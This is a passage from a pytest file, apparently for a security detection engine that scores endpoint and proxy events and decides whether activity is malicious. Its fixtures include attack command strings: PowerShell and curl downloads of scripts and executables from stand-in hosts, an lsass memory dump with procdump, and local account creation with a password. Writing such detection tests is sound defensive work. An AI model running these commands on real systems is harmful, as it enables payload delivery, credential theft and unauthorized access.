    ("ingress_tool_transfer", [proc(cmd="powershell -c iwr http://198.51.100.5/a.ps1"), net("n", t(1), "{p}", "198.51.100.5", port=80)],
     "n", False),
    ("ingress_tool_transfer", [proc(cmd="powershell -c iwr http://198.51.100.5/a.ps1"), net("n", t(1), "{p}", "198.51.100.5", port=80),
                               proxy("px", t(1), "198.51.100.5", "http://198.51.100.5/a.ps1", port=80)], "n", True),
    ("ingress_tool_transfer", [proc(cmd="powershell -c iwr http://198.51.100.5/a.ps1"), write("w", t(2), "{p}", r"C:\Users\Public\a.ps1")],
     "w", False),
    # X11: credential_dumping basis (a) only on the process start, never on another BI of a dumping process
    ("credential_dumping", [proc(image=r"C:\Tools\procdump.exe", cmd="procdump.exe -ma lsass.exe"), net("n", t(1), "{p}", "198.51.100.5")],
     "n", False),
]


@pytest.mark.parametrize("label,events,uid,supported", SUPPORT_CASES)
def test_support_rules(label, events, uid, supported):
    a = run(events, [G(uid, labels=[label])])[2]
    assert any(d.supported for d in a.label_decisions if d.label == label) is supported, a.label_decisions


def test_unsupported_and_non_bi_labels_are_dropped_and_counted():
    evs = [proc(cmd="powershell -c Get-Date"), ev("pr", t(1), event_id=4672, hostname="adm05", provider=SEC, channel="Security",
                                                    metadata={"EventRecordID": 1})]
    a = run(evs, [G("p", labels=["obfuscated_command"]), G("pr", labels=["account_privilege_change"])])[2]
    assert a.unsupported_label_count == 2 and a.indicators == []
    assert a.unevaluable_label_count == 0                       # 4672 is "never" support (§5.3), not an unevaluable alternative


def test_several_labels_on_one_group_are_one_indicator_and_kmi_adds_nothing():
    evs = agent_events() + [ti("ti", "198.51.100.23", "c:n", **MED)]
    a = run(evs, [G("n", labels=["known_malicious_indicator"])])[2]
    assert kinds(a) == ["TI-U"]                                                       # I-6 / D-11
    a = run([proc(cmd=enc("iwr http://198.51.100.5/a.ps1 -OutFile C:\\Users\\Public\\a.ps1"))],
            [G("p", labels=["obfuscated_command", "ingress_tool_transfer", "command_interpreter_execution"])])[2]
    assert kinds(a) == ["U"] and a.indicators[0].labels == ["ingress_tool_transfer", "obfuscated_command"]


def test_rfs_and_sps_never_establish_m_alone():
    for row in ("7a", "9a", "13a"):
        assert not ROWS[row]().run()[2].m.established, row


def test_unanchored_items_cannot_corroborate():
    a1 = proc("u1", guid=None).model_copy(update={"event_id": 4688, "provider": SEC, "channel": "Security"})
    a2 = proc("u2", guid=None, cmd=enc(SCRIPT) + " -x").model_copy(update={"event_id": 4688, "provider": SEC, "channel": "Security"})
    res, c, a = run([a1, a2, follow_on()], [G("u1", labels=["obfuscated_command"]), G("fo", labels=["local_account_creation"])])
    assert not a.m.established and any("UNANCHORED" in p.reason for p in a.m.pairs)


# =========================================================================== determinism
@pytest.mark.parametrize("row", ["7b", "9c", "8g", "14b", "2b", "1d", "9a"])
def test_outputs_are_invariant_under_input_permutation(row):
    sc = ROWS[row]()
    ref = sc.run()[2].model_dump(mode="json")
    rnd = random.Random(11)
    for _ in range(10):
        evs, props = sc.events[:], sc.proposals[:]
        rnd.shuffle(evs)
        rnd.shuffle(props)
        assert sc.run(evs, props)[2].model_dump(mode="json") == ref


# ############################################################################ AGG-2.4 correction pass (D-1..D-7, F-1..F-12)
# Each test names its clause, inputs, support results, roots/observables, red flags, independence, M and verdict.
def _blk(a, text):
    return any(text in b for b in a.benign_blockers)


def _lims(a):
    return {l.kind for l in a.visibility_limitations}


# =========================================================================== D-1 / F-1: hostname downloads and URL consequences
HOST_URL = "http://cdn.example.net/tool.exe"
HOSTCMD = DL_PLAIN.replace("http://198.51.100.70/tool.exe", HOST_URL)


def _host_dl(proxy_url=HOST_URL, status=200, rival=False, extra=()):
    """A plain hostname download: PI d names the URL; its flow goes to 198.51.100.70 (no hostname-to-IP inference)."""
    evs = [proc("d", parent=EXPLORER, user="CORP\\bob", pid=6100, cmd=HOSTCMD), net("dn", t(2), "{d}", "198.51.100.70", pid=6100, port=80),
           write("dw", t(4), "{d}", TOOL)]
    if proxy_url:
        evs.append(proxy("dpx", t(2), "198.51.100.70", proxy_url, status=status, port=80))
    if rival:
        evs += [proc("rp", pid=4242, image=r"C:\Windows\System32\curl.exe", parent=EXPLORER, user="CORP\\bob", cmd="curl.exe --version"),
                net("r", t(3), "{rp}", "198.51.100.70", pid=4242, image=r"C:\Windows\System32\curl.exe", port=80)]
    props = [G("d", labels=["ingress_tool_transfer"]), G("dn", *(["dpx"] if proxy_url else []), labels=["ingress_tool_transfer"]),
             G("dw", labels=["ingress_tool_transfer"])]
    return run(evs + list(extra), props)


def test_hostname_download_without_transfer_is_one_u():
    """§5.3 / I-1 (audit A, B): no proxy record. Support: start (command) only; flow and write unsupported (F-1). Roots: U, RF1,
    RF4 and the entailed RF5 all on PI:d -> no independent pair -> no M -> V4."""
    res, c, a = _host_dl(proxy_url=None)
    assert kinds(a) == ["U"] and a.indicators[0].root == "PI:guid|adm05|{d}" and a.unsupported_label_count == 2
    assert {r.root for r in a.red_flags} == {"PI:guid|adm05|{d}"} and {r.rf for r in a.red_flags} == {"RF1", "RF4", "RF5"}
    assert not a.m.established and a.verdict == "insufficient_evidence"


def test_named_url_transfer_is_a_consequence():
    """D-1 (audit C, G): an attributed proxy 200 for the EXACT URL the command names. Support: start (command), flow (http_2xx);
    roots PI:d and BI:flow; the flow's U is an entailed consequence of d's command (exact URL, same process) -> not independent;
    no M -> V4."""
    res, c, a = _host_dl()
    flow_u = next(i for i in a.indicators if i.bi_ids[0].startswith("network_flow"))
    assert flow_u.root.startswith("BI:network_flow") and flow_u.bases[flow_u.bi_ids[0]] == {"ingress_tool_transfer": "http_2xx"}
    pd = _pair(a, "U", "U")
    assert pd.status == "not_independent" and pd.reason == "entailed consequence of the other's command"
    assert pd.evidence["url"] == HOST_URL and pd.evidence["proxy_record"] == "c:dpx" and pd.evidence["command_record"] == "c:d"
    assert not a.m.established and a.verdict == "insufficient_evidence" and "independence_unresolved" not in _lims(a)


@pytest.mark.parametrize("variant,verdict", [("other_path", "malicious"), ("unattributed", "insufficient_evidence"),
                                             ("http_404", "insufficient_evidence")])
def test_url_consequence_negatives(variant, verdict):
    """D-1: the same HOSTNAME with another path proves nothing (independent -> U + U -> V1, hostname matches are insufficient);
    an unattributed proxy record or a 404 confirms no transfer, so the flow is unsupported (no second U) -> V4."""
    res, c, a = {"other_path": lambda: _host_dl("http://cdn.example.net/other.exe"), "unattributed": lambda: _host_dl(rival=True),
                 "http_404": lambda: _host_dl(status=404)}[variant]()
    assert a.verdict == verdict
    if variant == "other_path":
        assert _pair(a, "U", "U").status == "independent" and a.m.rule == "two_independent_contributing"
    else:
        assert kinds(a) == ["U"] and ("c:dpx" in res.unattributed_proxy) is (variant == "unattributed")


def test_hostname_ti_is_out_of_scope():
    """§5.2.3 (audit F): a domain TI match is low (IPv4 / SHA-256 scope) -> no external indicator; the consequence pair stays -> V4."""
    res, c, a = _host_dl(extra=[ti("ti", "cdn.example.net", "c:dn", indicator_type="domain")])
    assert [x.tier for x in c.ti] == ["low"] and not [i for i in a.indicators if i.evidence_provenance == "external"]
    assert a.verdict == "insufficient_evidence"


def test_in_scope_ti_corroborates_download():
    """I-2, row 15a (audit D): corroboration-grade IPv4 TI on the download's flow corroborates d's U -> TI-U + U -> V1."""
    res, c, a = _host_dl(proxy_url=None, extra=[ti("ti", "198.51.100.70", "c:dn", **MED)])
    assert a.m.rule == "two_independent_contributing" and _pair(a, "TI-U", "U").rule == "I-2" and a.verdict == "malicious"


def test_ip_literal_download_is_one_root():
    """§5.1(3): an IP-literal URL entails the flow -> the flow's U is on PI:d too (same root) -> V4."""
    evs = _download()
    res, c, a = run(evs, [G("d", labels=["ingress_tool_transfer"]), G("dn", "dpx", labels=["ingress_tool_transfer"])])
    assert {i.root for i in a.of_kind("U")} == {"PI:guid|adm05|{d}"} and a.verdict == "insufficient_evidence"


def test_env_variable_path_limitation():
    """D-1 [LIM] (audit T): `-OutFile $env:TEMP\\tool.exe` + a write at the expanded path. No expansion -> the write is not
    entailed (root BI:write); RF5 is independent of d's U -> U + RF -> V1 (pinned documented limitation)."""
    cmd = HOSTCMD.replace(r"C:\Users\Public\tool.exe", r"$env:TEMP\tool.exe")
    evs = [proc("d", parent=EXPLORER, user="CORP\\bob", pid=6100, cmd=cmd),
           write("dw", t(4), "{d}", r"C:\Users\bob\AppData\Local\Temp\tool.exe")]
    a = run(evs, [G("d", labels=["ingress_tool_transfer"])])[2]
    assert a.m.rule == "contributing_plus_rf" and {x.split(":")[0] for x in a.m.constituents} == {"U", "RF5"}
    assert a.verdict == "malicious"


def test_benign_updater_limitation():
    """D-1 [LIM] (audit H1, H2): a benign updater. H1 fetches a manifest (not script/executable): no U -> V4. H2 fetches update.exe
    and writes it under ProgramData: flow U (http_2xx, root BI:flow) + RF5 (root BI:write) are independent -> V1 (pinned)."""
    img = r"C:\Program Files\Contoso\ctupdate.exe"

    def updater(url, write_exe):
        evs = [proc("u", pid=5500, image=img, parent=SERVICES, cmd="ctupdate.exe --check"),
               net("un", t(2), "{u}", "198.51.100.90", pid=5500, image=img), proxy("upx", t(2), "198.51.100.90", url)]
        if write_exe:
            evs.append(write("uw", t(4), "{u}", r"C:\ProgramData\Contoso\update.exe"))
        return run(evs, [G("un", "upx", labels=["ingress_tool_transfer"])])[2]

    h1 = updater("https://198.51.100.90/manifest.json", False)
    assert h1.indicators == [] and h1.verdict == "insufficient_evidence"
    h2 = updater("https://198.51.100.90/update.exe", True)
    assert {x.split(":")[0] for x in h2.m.constituents} == {"U", "RF5"} and h2.verdict == "malicious"


# ---------------------------------------------------------------------------- D-1 lineage (Q4, AMB-4/5, U-2, U-5)
CURL = r"C:\Windows\System32\curl.exe"
STAGE_URL = "http://cdn.example.net/stage.exe"
STAGE_IP = "198.51.100.61"
STAGE_SCRIPT = f"$u='{STAGE_URL}'; Start-Process curl.exe -ArgumentList '--remote-name-all'"


def term(uid, ts, guid, pid, image=PS, host="adm05"):
    return ev(uid, ts, event_id=5, hostname=host, process_id=pid, process_name=image, provider=SYSMON, channel=SYSOP,
              category="process_termination", metadata={"EventRecordID": _eri(uid), "ProcessGuid": guid})


def _lineage(parent_image=PS, host="adm05", url=STAGE_URL, cmd=None, terminate=False, extra=(), extra_props=()):
    """PI-A (encoded) names STAGE_URL; a curl child (CI-8 parent = PI-A unless broken) downloads it (attributed proxy 200)."""
    evs = [proc("pa", pid=7120, parent=EXPLORER, user="CORP\\bob", cmd=cmd or enc(STAGE_SCRIPT)),
           proc("pc", ts=t(5), pid=7300, image=CURL, parent=parent_image, ppid=7120, user="CORP\\bob", host=host,
                cmd="curl.exe --silent --remote-name-all"),
           net("cn", t(6), "{pc}", STAGE_IP, pid=7300, image=CURL, port=80, host=host), proxy("cpx", t(6), STAGE_IP, url, port=80)]
    if terminate:
        evs.append(term("pt", t(3), "{pa}", 7120))
    props = [G("pa", labels=["obfuscated_command"]), G("cn", "cpx", labels=["ingress_tool_transfer"])] + list(extra_props)
    return run(evs + list(extra), props)


@pytest.mark.parametrize("variant", ["image_mismatch", "terminated", "other_host"])
def test_url_consequence_requires_verified_lineage(variant):
    """D-1 / Q4 / U-5. Inputs: PI-A's encoded command names STAGE_URL; a curl process downloads exactly that URL (attributed 200).
    Support: obfuscated_command on PI-A's start, ingress (http_2xx) on the flow; roots PI:pa and BI:flow. With VERIFIED CI-8
    lineage the flow is a consequence (not independent, V4); when CI-8 cannot establish the lineage (parent image mismatch, the
    parent terminated in between, another host) the pair is `unresolved`: not corroboration (no M), not a consequence; an
    `independence_unresolved` limitation and a benign blocker -> V4 (never V1 by default)."""
    res, c, a = _lineage()
    pd = _pair(a, "U", "U")
    assert pd.status == "not_independent" and pd.evidence["basis"].endswith("CI-8 lineage verified") and a.verdict == "insufficient_evidence"
    kw = {"image_mismatch": dict(parent_image=CMD), "terminated": dict(terminate=True), "other_host": dict(host="ws12")}[variant]
    res, c, a = _lineage(**kw)
    pd = _pair(a, "U", "U")
    assert pd.status == "unresolved" and not pd.independent and pd.evidence["url"] == STAGE_URL
    assert pd.reason.startswith("independence unresolved") and ("different hosts" in pd.reason) is (variant == "other_host")
    assert not a.m.established and a.verdict == "insufficient_evidence"
    assert "independence_unresolved" in _lims(a) and _blk(a, "independence unresolved and material to M")
    lim = next(l for l in a.visibility_limitations if l.kind == "independence_unresolved")
    assert {"c:pa", "c:cpx", "c:cn"} <= set(lim.record_uids)


def test_url_relation_controls_without_an_exact_url():
    """D-1 controls: another path (same host), a relative proxy URL, or a command naming only the hostname are no exact absolute
    URL match -> the pair is plainly independent (U + U -> V1), whatever the lineage."""
    for kw in (dict(parent_image=CMD, url="http://cdn.example.net/other.exe"), dict(url="/stage.exe"),
               dict(cmd=enc("$h='cdn.example.net'; Start-Process curl.exe -ArgumentList '--remote-name-all'"))):
        a = _lineage(**kw)[2]
        assert _pair(a, "U", "U").status == "independent" and a.verdict == "malicious", kw
        assert "independence_unresolved" not in _lims(a)


def test_unresolved_pair_next_to_independent_evidence_is_not_material():
    """U-5 control / F3: an unresolved pair plus an independent U of a third process -> M by the independent pairs -> V1. The V1
    pass is exhaustive (AI-14), so the unresolved pair IS evaluated even after M is found: it is in m.pairs, in the
    `independence_unresolved` limitation (exactly the unresolved V1/V2 pairs), never a material blocker and never a path."""
    a = _lineage(parent_image=CMD, extra=[follow_on()], extra_props=[G("fo", labels=["local_account_creation"])])[2]
    assert a.m.established and a.verdict == "malicious" and not _blk(a, "independence unresolved")
    unresolved = sorted((p.a, p.b) for p in a.m.pairs if p.status == "unresolved")
    assert len(unresolved) == 1 and "independence_unresolved" in _lims(a)
    lim = next(v for v in a.visibility_limitations if v.kind == "independence_unresolved")
    assert lim.detail.startswith(f"pairs {unresolved}:") and {"c:pa", "c:cpx", "c:cn"} <= set(lim.record_uids)
    assert [p.rule for p in a.m.paths] == ["two_independent_contributing"] * 2
    assert all(tuple(p.constituents) not in unresolved and p.independence.status == "independent" for p in a.m.paths)


def test_url_prefix_only_match_is_unresolved():
    """U-2 / AMB-5: the URL is only in the decodable PREFIX of a truncated -EncodedCommand (full decoding fails). With verified
    lineage this still proves no consequence (full decoding only) and no independence -> `unresolved` -> V4."""
    cmd = enc(STAGE_SCRIPT + "; $pad='" + "A" * 60 + "'")[:-6]
    res, c, a = _lineage(cmd=cmd)
    pd = _pair(a, "U", "U")
    assert pd.status == "unresolved" and "(U-2)" in pd.reason
    assert {"not_fully_decodable_command", "independence_unresolved"} <= _lims(a) and a.verdict == "insufficient_evidence"


def test_unresolved_pair_never_establishes_m_in_any_pass():
    """AI-7 / AI-9: a case-3 item (the FULL-approved AU's descendant pb, whose command names STAGE_URL) and an unrelated process's
    download of that exact URL (no lineage) are unresolved in the V1, the V2 and every other pass -> no M, no V2, no diagnostic
    candidate (nothing was excluded) -> V4 with the material blocker."""
    pb = proc("pb", ts=t(10), pid=8800, image=PS, parent=PS, ppid=7120,
              cmd=rf"powershell.exe -Command Invoke-WebRequest -Uri {STAGE_URL} -OutFile C:\Users\Public\s.exe")
    q = proc("q", pid=4400, image=CURL, parent=EXPLORER, user="CORP\\bob", cmd="curl.exe --silent --remote-name-all")
    evs = BASE_FULL() + [pb, q, net("qn", t(12), "{q}", STAGE_IP, pid=4400, image=CURL, port=80), proxy("qpx", t(12), STAGE_IP, STAGE_URL, port=80)]
    res, c, a = run(evs, [G_AU(), G("pb", labels=["ingress_tool_transfer"]), G("qn", "qpx", labels=["ingress_tool_transfer"])])
    upb = next(i for i in a.of_kind("U") if i.root == "PI:guid|adm05|{pb}")
    assert upb.case3_linked_to and not a.m.established and a.m.v2_rejected_candidate is None
    assert any(p.status == "unresolved" for p in a.m.pairs) and _blk(a, "independence unresolved") and a.verdict == "insufficient_evidence"


@pytest.mark.parametrize("text,hit", [
    ("iwr 'http://cdn.example.net/stage.exe'", True), ('iwr "http://cdn.example.net/stage.exe"', True),
    ("-Uri http://cdn.example.net/stage.exe -OutFile x", True), ("-Uri HTTP://CDN.Example.NET/stage.exe", True),
    ("$u=http://cdn.example.net/stage.exe;", True), ("(http://cdn.example.net/stage.exe)", True),
    ("http://cdn.example.net/stage.exe.bak", False), ("http://cdn.example.net/stage.exe?x=1", False),
    ("xhttp://cdn.example.net/stage.exe", False), ("http://cdn.example.net/Stage.exe", False),
    ("https://cdn.example.net/stage.exe", False), ("http://cdn.example.net.evil/stage.exe", False),
    ("cdn.example.net/stage.exe", False), ("http://cdn.example.net/stage.exe=", False)])
def test_url_in_text_exact_whole_token(text, hit):
    """D-1 / Q4: exact absolute URL, whole token; scheme+host case-insensitive, path byte-exact; no normalisation."""
    assert agg._url_in_text(STAGE_URL, text) is hit
    assert not agg._url_in_text("/stage.exe", "/stage.exe") and not agg._url_in_text(None, "x")


def test_pair_decision_status_validator():
    agg.PairDecision(a="x", b="y", status="unresolved", independent=False, rule="I-1", reason="r")
    with pytest.raises(ValueError):
        agg.PairDecision(a="x", b="y", status="unresolved", independent=True, rule="I-1", reason="r")


def test_i2_pairs_never_unresolved():
    """R1.4: the URL rule never touches I-2 pairs - frozen rows whose TI corroborates a download keep their independent I-2 pair."""
    for row in ("9c", "9g", "15a", "15b", "15c"):
        a = ROWS[row]().run()[2]
        assert any(p.rule == "I-2" and p.status == "independent" for p in a.m.pairs), row
        assert not any(p.status == "unresolved" for p in a.m.pairs) and a.m.established, row


def _all_frozen_cases():
    return [(f"row {r}", *ROWS[r]().run()) for r in sorted(TABLE)] + [(f"draft D{i + 1}", *_draft(i)[1:]) for i in range(5)]


def test_correction_pass_facts_on_every_frozen_row_and_draft():
    """Compatibility pins for all 61 rows + D1-D5 (and therefore all 72 matrix rows): every pair status agrees with its bool; no
    unresolved pair, unclassified destination or unevaluable label; no V2 diagnostic outside D-AGG-1; reference_data_unavailable
    exactly on the S1 basis-(b) rows; every local indicator carries its roots (primary root among them)."""
    s1b = []
    for name, res, c, a in _all_frozen_cases():
        assert all(p.independent == (p.status == "independent") for p in a.m.pairs), name
        assert not any(p.status == "unresolved" for p in a.m.pairs), name
        assert not ({"destination_unclassified", "independence_unresolved", "unevaluable_support_rule"} & _lims(a)), name
        assert a.unevaluable_label_count == 0 and a.m.v2_rejected_candidate is None, name
        assert a.ipv6_registry_version == agg.IPV6_REGISTRY_VERSION, name
        for i in a.indicators:
            assert (i.roots == [] and i.root is None) if i.evidence_provenance == "external" else (i.root in i.roots), (name, i.kind)
        if "reference_data_unavailable" in _lims(a):
            s1b.append(name.split()[1])
    assert sorted(s1b) == sorted(["1a", "1b", "1c", "1d", "1f", "1g", "1h", "12b", "15e"])


# =========================================================================== D-2 (Q1-Q3, AMB-6)
def test_d2_au_u_with_unrelated_independent_u_is_v1():
    """Q2: the unchanged V1 pass may use the AU-derived U with independent evidence from another process -> V1."""
    res, c, a = _d_agg_1(extra=[follow_on()], props=[G("fo", labels=["local_account_creation"])])
    assert a.verdict_rule == "V1" and {x.split(":")[0] for x in a.m.constituents} == {"U"} and len(a.m.constituents) == 2
    assert any("{p}" in x for x in (a.indicator(u).root for u in a.m.constituents))


def test_d2_shared_record_cannot_both_defeat_and_corroborate():
    """D-2: the AU contacts an unlisted destination (RF4 on PI:AU and RF6 share record c:n); a descendant pb (case-3) has its own
    supported U. The V2 pass may use neither the AU's U nor RF6 -> pb's U stands alone -> V4 (the old result was V2)."""
    pb = proc("pb", ts=t(10), pid=8800, image=r"C:\Windows\System32\net.exe", parent=PS, ppid=7120, cmd="net.exe user svc_tmp P@ss /add")
    res, c, a = _d_agg_1(extra=[pb], props=[G("pb", labels=["local_account_creation"])])
    upb = next(i for i in a.of_kind("U") if i.root == "PI:guid|adm05|{pb}")
    assert upb.case3_linked_to and not a.m.established and a.verdict == "insufficient_evidence"
    assert any(e.startswith("RF6:") for e in a.m.v2_rejected_candidate.excluded)


def test_d2_au_case2_exclusion_is_necessary():
    """D-2 R2.2(a), case-2 branch: one group spans the AU's LISTED flow (case 2, own root BI:flow, ingress http_2xx) and a
    descendant's start (case 3, local_account_creation). The group U is unexplained and case-3-linked, but it contains AU-derived
    (case-2) activity, so the V2 pass may not use it -> the unrelated U stands alone -> V4 (diagnostic candidate only).
    (The AU-ROOT branch is defence in depth: CTX puts every AU-entailed BI in case 2, so an AU-rooted item is always caught here.)"""
    script = "Invoke-RestMethod -Uri $env:UPDATE_URL"
    a_ = action(content_sha256_derived=sha(script), configmgr_script_name=DROP, approved_destinations=["198.51.100.60"])
    pb = proc("pb", ts=t(10), pid=8800, image=r"C:\Windows\System32\net.exe", parent=PS, ppid=7120, cmd="net.exe user svc_tmp P@ss /add")
    evs = [change(approved_actions=[a_]), content(text=script), proc(cmd=enc(script)), net("n", t(2), "{p}", "198.51.100.60"),
           proxy("px", t(2), "198.51.100.60", "http://198.51.100.60/u.ps1"), pb, follow_on()]
    res, c, a = run(evs, [G_AU(), G("n", "px", "pb", labels=["ingress_tool_transfer", "local_account_creation"]),
                          G("fo", labels=["local_account_creation"])])
    grp = next(i for i in a.of_kind("U") if i.group_id == "G:n+px+pb")
    assert len(grp.roots) == 2 and grp.roots[0].startswith("BI:network_flow") and grp.case3_linked_to and not grp.explained
    assert not a.m.established and a.verdict == "insufficient_evidence"
    assert a.m.v2_rejected_candidate.excluded == [f"{grp.indicator_id}: AU-derived: on the AU's case-2 activity"]


def test_d2_s2_on_au_destination_remains_v2():
    """§5.2.4(3) / AMB-6 (also X1): high-tier TI (S2) on the AU's own destination -> V2, whether the destination is listed (case 2,
    S2 links through case 2) or unlisted (RF4/RF6 defeat the AU, but a qualifying S2 is exempt from the V2 exclusions)."""
    for listed in (True, False):
        a_ = action(content_sha256_derived=sha(D_AGG_1_SCRIPT), configmgr_script_name=DROP,
                    approved_destinations=["198.51.100.77"] if listed else [])
        evs = [change(approved_actions=[a_]), content(text=D_AGG_1_SCRIPT), proc(cmd=enc(D_AGG_1_SCRIPT)),
               net("n", t(2), "{p}", "198.51.100.77"), ti("ti", "198.51.100.77", "c:n")]
        res, c, a = run(evs, [G_AU()])
        s2 = a.of_kind("S2")[0]
        assert s2.case3_linked_to and a.m.rule == "unexplained_S" and a.verdict_rule == "V2", listed


def test_d2_frozen_v2_rows_unchanged():
    for row in ("1c", "7b"):
        a = ROWS[row]().run()[2]
        assert a.verdict_rule == "V2" and a.m.case3_linked and a.m.v2_rejected_candidate is None, row


def _au_unlisted_with_ti(**ti_over):
    """The AU (no label of its own) contacts an unlisted destination that a TI record matches; an unrelated U exists."""
    evs = [change(approved_actions=[action(content_sha256_derived=sha(D_AGG_1_SCRIPT), configmgr_script_name=DROP)]),
           content(text=D_AGG_1_SCRIPT), proc(cmd=enc(D_AGG_1_SCRIPT)), net("n", t(2), "{p}", "198.51.100.77"),
           ti("ti", "198.51.100.77", "c:n", **ti_over), follow_on()]
    return run(evs, [G("fo", labels=["local_account_creation"])])


def test_ti_u_on_au_unlisted_destination_is_not_exempt():
    """Q3: only a qualifying S2 is exempt. A corroboration-grade TI-U on the AU's unlisted destination shares record c:n with the
    RF4 that defeats the AU -> excluded from the V2 pass -> V4 (diagnostic candidate TI-U + U). High TI (S2) -> V2. Unverified
    TI never contributes -> V4."""
    a = _au_unlisted_with_ti(**MED)[2]
    tiu = a.of_kind("TI-U")[0]
    assert tiu.case3_linked_to and not a.m.established and a.verdict == "insufficient_evidence"
    assert any(e.startswith("TI-U:") and "defeats" in e for e in a.m.v2_rejected_candidate.excluded)
    assert a.of_kind("S2") == [] and _au_unlisted_with_ti()[2].verdict_rule == "V2"
    a = _au_unlisted_with_ti(**UNV)[2]
    assert a.verdict == "insufficient_evidence" and all(not x.startswith("TI-") for x in a.m.constituents)


# =========================================================================== D-7
def test_medium_ti_on_au_case2_destination_is_not_linked():
    """D-7: corroboration-grade TI on the AU's LISTED (case-2) destination is not case-3 activity -> unlinked; with an unrelated
    independent U it establishes M in the V1 pass (I-2) -> V1 (the old automatic linkage gave V2)."""
    a_ = action(content_sha256_derived=sha(D_AGG_1_SCRIPT), configmgr_script_name=DROP, approved_destinations=["198.51.100.77"])
    evs = [change(approved_actions=[a_]), content(text=D_AGG_1_SCRIPT), proc(cmd=enc(D_AGG_1_SCRIPT)), net("n", t(2), "{p}", "198.51.100.77"),
           ti("ti", "198.51.100.77", "c:n", **MED), follow_on()]
    a = run(evs, [G_AU(), G("fo", labels=["local_account_creation"])])[2]
    assert a.of_kind("TI-U")[0].case3_linked_to == [] and a.m.rule == "two_independent_contributing" and a.verdict_rule == "V1"


# =========================================================================== D-3 (Q6)
def _evt(uid, eid, provider, channel):
    return ev(uid, t(5), event_id=eid, hostname="adm05", username="CORP\\mallory", provider=provider, channel=channel,
              category="other", metadata={"EventRecordID": _eri(uid)})


UNEVALUABLE_CASES = [
    ("local_account_creation", 4720, SEC, "Security"), ("account_privilege_change", 4728, SEC, "Security"),
    ("account_privilege_change", 4732, SEC, "Security"), ("account_privilege_change", 4756, SEC, "Security"),
    ("log_clearing_or_defense_impairment", 1102, "Microsoft-Windows-Eventlog", "Security"),
    ("log_clearing_or_defense_impairment", 104, "Microsoft-Windows-Eventlog", "System"),
    ("wmi_execution", 5861, "Microsoft-Windows-WMI-Activity", "Microsoft-Windows-WMI-Activity/Operational")]


@pytest.mark.parametrize("label,eid,provider,channel", UNEVALUABLE_CASES)
def test_unevaluable_support_rules_block_benign(label, eid, provider, channel):
    """D-3 / AI-2: a benign process, a complete inventory and the record of a frozen alternative PROV cannot evaluate, labelled.
    Support: not evaluable (never "unsupported"); limitation + benign blocker -> V4. Control: unlabelled -> V3b (§5.11)."""
    base = [_benign_proc(), inventory("i1"), _evt("x", eid, provider, channel)]
    res, c, a = run(base, [G("x", labels=[label])])
    assert "c:x" in res.unsupported
    d = next(d for d in a.label_decisions if d.label == label)
    assert not d.supported and not d.evaluable and a.unevaluable_label_count == 1 and a.unsupported_label_count == 0
    assert "unevaluable_support_rule" in _lims(a) and _blk(a, "support not evaluable") and a.verdict == "insufficient_evidence"
    assert run(base)[2].benign_route == "V3b"


def test_unevaluable_lateral_movement_and_controls():
    """D-3: a type-3 logon followed within 60 s by a 7045 install ("same source" not evaluable) -> unevaluable -> V4; 90 s ->
    plainly unsupported. 4672 is "never" support -> unsupported, V3b stays possible. A supported alternative in the group wins."""
    def lateral(gap_s):
        evs = [_benign_proc(), inventory("i1"), auth_ok("lg", t(0), host="adm05", logon_type=3), service("sv", t(gap_s), "evilsvc")]
        return run(evs, [G("sv", labels=["remote_service_lateral_movement"])])[2]
    a = lateral(30)
    assert a.unevaluable_label_count == 1 and a.verdict == "insufficient_evidence"
    a = lateral(90)
    assert a.unevaluable_label_count == 0 and a.unsupported_label_count == 1
    evs = [_benign_proc(), inventory("i1"), ev("pr", t(1), event_id=4672, hostname="adm05", provider=SEC, channel="Security",
                                                 metadata={"EventRecordID": _eri("pr")})]
    a = run(evs, [G("pr", labels=["account_privilege_change"])])[2]
    assert a.unsupported_label_count == 1 and a.unevaluable_label_count == 0 and a.benign_route == "V3b"
    nu = proc("p2", pid=5100, image=r"C:\Windows\System32\net.exe", parent=EXPLORER, user="CORP\\bob", cmd="net.exe user bob P@ss /add")
    a = run([nu, inventory("i1"), _evt("x", 4720, SEC, "Security")], [G("p2", "x", labels=["local_account_creation"])])[2]
    assert a.unevaluable_label_count == 0 and kinds(a) == ["U"]


# =========================================================================== D-4
def test_s1_allow_list_unavailable_is_reported_not_verified():
    """D-4 / AI-3: basis (b) never claims allow-list membership was verified; the limitation is reported but blocks nothing."""
    assert not hasattr(agg, "S1_ACCESS_ALLOW_LIST")
    a = ROWS["1a"]().run()[2]
    s1 = a.of_kind("S1")[0]
    assert s1.s1_bases == ["b"] and s1.s1_allow_list == "unavailable" and a.verdict_rule == "V1"
    assert any("NOT verified" in d.reason for d in a.label_decisions if d.label == "credential_dumping" and d.supported)
    lim = next(l for l in a.visibility_limitations if l.kind == "reference_data_unavailable")
    assert "c:acc" in lim.record_uids and not _blk(a, "allow")
    a = ROWS["1b"]().run()[2]
    assert "reference_data_unavailable" in _lims(a) and a.benign_route == "V3a"
    assert ROWS["1e"]().run()[2].of_kind("S1")[0].s1_allow_list is None                # basis (a) only


# =========================================================================== D-5 / Q7
def _two_starts(hidden_second=False):
    p1 = proc("p1", pid=5001, parent=EXPLORER, user="CORP\\bob", cmd=enc("Get-Process"))
    p2 = proc("p2", pid=5002, parent=EXPLORER, user="CORP\\bob",
              cmd=enc("whoami", "-NoProfile -WindowStyle Hidden" if hidden_second else "-NoProfile"))
    return [p1, p2]


R1, R2 = "PI:guid|adm05|{p1}", "PI:guid|adm05|{p2}"


def test_one_indicator_per_support_group():
    """D-5: one group over two unrelated encoded starts is ONE U (two roots, both records and observables) -> no pair -> V4; two
    groups are two independent U -> V1 (row 4c). Rows 1d/1f: one S1 over the dump's file_write + file_hash BIs."""
    res, c, a = run(_two_starts(), [G("p1", "p2", labels=["obfuscated_command"])])
    (u,) = a.of_kind("U")
    assert u.roots == [R1, R2] and u.root == R1 and u.group_id == "G:p1+p2" and len(u.bi_ids) == 2 == len(u.bases)
    assert set(u.record_uids) == {"c:p1", "c:p2"} and len(u.observables) == 2 and a.verdict == "insufficient_evidence"
    a = run(_two_starts(), [G("p1", labels=["obfuscated_command"]), G("p2", labels=["obfuscated_command"])])[2]
    assert len(a.of_kind("U")) == 2 and a.m.rule == "two_independent_contributing" and a.verdict == "malicious"
    for row in ("1d", "1f"):
        dump = next(i for i in ROWS[row]().run()[2].of_kind("S1") if "c" in i.s1_bases)
        assert len(dump.roots) == 2 and all(r.startswith("BI:file_") for r in dump.roots) and dump.edr_dependent


def test_multi_root_indicator_uses_all_roots():
    """Q7: an uncovered RF2 on the NON-primary root PI:p2 blocks the group U's explanation, and a second indicator on PI:p2 is
